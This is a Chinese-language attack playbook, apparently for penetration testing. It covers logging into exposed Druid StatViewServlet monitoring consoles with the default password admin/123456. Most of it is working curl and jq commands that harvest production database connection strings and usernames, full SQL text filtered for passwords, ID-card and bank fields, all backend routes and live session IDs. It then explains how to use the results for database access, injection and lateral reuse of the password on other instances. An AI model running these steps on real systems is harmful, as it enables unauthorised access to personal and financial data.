# Druid StatViewServlet 默认口令 admin/123456 → 生产库 DSN / 全量 SQL / 全量 URI / 活跃会话

## 0. 指纹与阴性基线（必做，否则易把 SPA 兜底当 Druid）
```bash
H='https://<HOST>'; D="$H/prod-api/druid"
# 未登录访问监控 JSON → 302 + 0B，Location 指向 <站点根>/druid/login.html
curl -sk --noproxy '*' -D - -o /dev/null "$D/basic.json"
# login.html 含 <title>druid monitor</title> 与 loginUsername/loginPassword
curl -sk --noproxy '*' "$D/login.html" | grep -E 'druid monitor|loginUsername|submitLogin'
```
判据：**302 的 Location 就是真实 context path**（本例 `/prod-api/druid/`，不是 `/druid/`）。别自己硬拼前缀。
假阳性：返回 200 的大体积 HTML（SPA 兜底页）；或 200 但不带 `{"ResultCode":..,"Content":..}` 信封。

## 1. 默认口令一发生死
```bash
curl -sk --noproxy '*' -c druid.jar -o login.body -D login.hdr \
  -X POST "$D/submitLogin" \
  --data-urlencode 'loginUsername=admin' --data-urlencode 'loginPassword=123456'
# 命中：200 / 7B  "success"  + Set-Cookie: JSESSIONID=<REDACTED>; Path=/; HttpOnly
# 未中：200 / 5B  "error"
```
Druid 的 `success`(7B) / `error`(5B) 是纯文本语义，无频控。只做默认/常见口令点验证（admin/admin、admin/admin123、
druid/druid、ruoyi/123456 等），**单入口 ≤50 次 / ≤5 分钟，命中即停，不做字典强度验证**。

## 2. 逐项取证（全部只读 GET，复用同一 cookie jar）
```bash
# ① 版本 / 运行时 / 绝对部署路径 / 启动时间
curl -sk --noproxy '*' -b druid.jar "$D/basic.json"
# {"ResultCode":1,"Content":{"Version":"1.2.16","JavaVersion":"11.0.21",
#   "JavaClassPath":"/opt/<app>/app/<app>.jar","StartTime":"..."}}

# ② 生产库 DSN 与账号（注意：Password 字段 Druid 默认脱敏，通常不回）
curl -sk --noproxy '*' -b druid.jar "$D/datasource.json" -o ds.json
# {"Content":[{"DbType":"mysql","URL":"jdbc:mysql://localhost:33066/<db>?useUnicode=true&...",
#   "UserName":"root","InitialSize":50,"MaxActive":200,"LogicConnectCount":354345,"ExecuteCount":402652}]}
# 判读：LogicConnectCount/ExecuteCount 达十万级 ⇒ 真实生产库，不是测试实例

# ③ 全量 SQL（表结构、认证 SQL、写入频率全在里面）
curl -sk --noproxy '*' -b druid.jar "$D/sql.json" -o sql.json
jq -r '.Content[]?|.SQL' sql.json | grep -iE 'insert into|password|id_card|bank_no|withdraw' | head -20

# ④ 全量后端 URI（替代爬虫的接口地图）
curl -sk --noproxy '*' -b druid.jar "$D/weburi.json" -o weburi.json
jq -r '.Content[]?|.URI' weburi.json | head -80

# ⑤ 运行态 / 活跃会话
curl -sk --noproxy '*' -b druid.jar "$D/webapp.json"     # ContextPath/RequestCount/SessionCount/JdbcExecuteCount
curl -sk --noproxy '*' -b druid.jar "$D/websession.json" # SESSIONID / RemoteAddress / 请求时间轴
```
**写面禁碰**：`reset-all.json` 等会改动监控统计，别碰。

## 3. 三个可直接转产的用途
1. `datasource.json` → 库里是什么库、什么端口、什么账号（本例 `localhost:33066/<db>` + root）。
   若该端口公网可达或已有机权限（SSH/容器），这就是直达数据面的坐标。
2. `sql.json` → 表名 + 列名 + 认证 SQL 原文。后续做注入验证、越权读、fuzz 时不用盲猜字段。
   本例直接给出 `user` / `user_certification`（phone,name,id_card,bank_name,bank_no,zfb）/ `user_withdraw` / `user_order` 四张核心表的完整列结构。
3. `weburi.json` → 数百条带执行次数与最近访问时间的真实路由，是匿名接口扫描/越权普查的最高命中输入源。

## 4. 判据与失败原因
- 真 Druid：未登录 302 → `/druid/login.html`；submitLogin 回纯文本 success/error；登录后 JSON 统一 `{"ResultCode":1,"Content":...}`。
- 失败 1：context path 猜错 → **一律从 302 的 Location 取**，不要硬拼。
- 失败 2：被平台代理改写（302 变 200、Set-Cookie 丢失）→ 必须 `curl -sk --noproxy '*'`。
- 失败 3：只用 `-b` 没 `-c`，会话没落盘 → 后续全 302。cookie jar 必须同一文件。
- 失败 4：口令已加固（success → error）→ 本条不成立，转暴露面判定（actuator / prometheus 反推 StatViewServlet）。
- 失败 5：HTTP 200 但是业务 JSON（无 ResultCode 信封）→ 打错应用。

## 5. 附：把 Druid 当"服务端行为 oracle"用
`sql-<ID>.json` 的 `ExecuteCount` / `FetchRowCount` / `EffectedRowCount` 可以做**逐条 SQL 级差分**，
用来回答"某个匿名接口到底有没有下沉到某条 SQL"这类本来不可观测的问题：
1) 读基线 → 2) 打一发被测接口 → 3) 再读计数 → 4) 做阴性对照（构造一个必被前置校验拦下的请求，确认计数不动）。
缺第 4 步就会把并发打站的噪声当成果。

## 6. 同源横向（部署未改默认配置时）
同一套部署的其它 vhost / 实例往往共用同一 Druid 配置，可逐个试同一口令；
但只做点验证，不要在多个实例上叠加字典量。